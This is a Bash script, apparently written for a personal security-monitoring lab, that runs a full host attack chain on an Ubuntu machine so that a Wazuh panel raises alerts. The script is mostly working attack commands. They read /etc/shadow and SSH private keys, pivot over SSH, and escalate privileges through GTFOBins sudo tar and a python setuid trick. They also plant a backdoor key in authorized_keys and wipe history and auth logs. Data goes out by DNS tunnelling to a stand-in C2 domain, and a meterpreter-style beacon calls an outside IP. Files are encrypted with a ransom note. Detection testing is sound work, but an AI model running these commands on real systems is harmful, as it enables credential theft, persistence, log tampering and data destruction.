#!/bin/bash
# =====================================================================
#  Mahir Mini-SOC - MASTER HOST SALDIRISI (Ubuntu hedefte, destek olarak)
#  Tek calistirmada tum host taktiklerini tetikler + korelasyon
#  SADECE kendi lab'inda!
# =====================================================================
say(){ echo -e "\n\033[1;33m### $1 ###\033[0m"; }

say "1 Credential Access (shadow + ssh key)"
sudo /usr/bin/find /etc/hostname -exec cat /etc/shadow \; >/dev/null
cat ~/.ssh/id_rsa >/dev/null 2>&1

say "2 Lateral Movement (pivot denemesi)"
timeout 4 ssh -o StrictHostKeyChecking=no -o ConnectTimeout=3 destek@10.10.10.30 'id' 2>/dev/null

say "3 Collection (hassas veri arsivleme)"
tar -czf /tmp/calinan.tar.gz /etc/passwd ~/.env ~/belgeler 2>/dev/null

say "4 Privilege Escalation (GTFOBins tar + capability python)"
sudo /usr/bin/tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec='id' 2>/dev/null
python3 -c 'import os;os.setuid(0);os.system("id")' 2>/dev/null

say "5 Persistence (authorized_keys arka kapi)"
mkdir -p ~/.ssh && chmod 700 ~/.ssh
echo 'ssh-rsa AAAAB3-SALDIRGAN kali@c2' >> ~/.ssh/authorized_keys

say "6 Defense Evasion (iz temizleme)"
cat /dev/null > ~/.bash_history
echo x > /tmp/s.txt && shred -u /tmp/s.txt
sudo /usr/bin/find /etc/hostname -exec truncate -s 0 /var/log/auth.log \;

say "7 DNS Tunneling (exfil)"
for i in $(seq 1 60); do S=$(head -c 40 /dev/urandom|xxd -p|tr -d '\n'); dig +short "$S.exfil.c2.com" @8.8.8.8 >/dev/null; done

say "8 C2 beacon (bilinen arac UA)"
curl -s -A meterpreter http://192.168.1.122:8080/ >/dev/null 2>&1

say "9 Impact / Ransomware (toplu sifreleme)"
cd ~/belgeler 2>/dev/null && for f in *.txt; do openssl enc -aes-256-cbc -pbkdf2 -k FIDYE -in "$f" -out "$f.locked" 2>/dev/null && rm -f "$f"; done
echo "TUM DOSYALARINIZ SIFRELENDI. BITCOIN GONDERIN." > ~/belgeler/README_FIDYE.txt 2>/dev/null

say "BITTI -> Wazuh paneli (Last 15 min)"
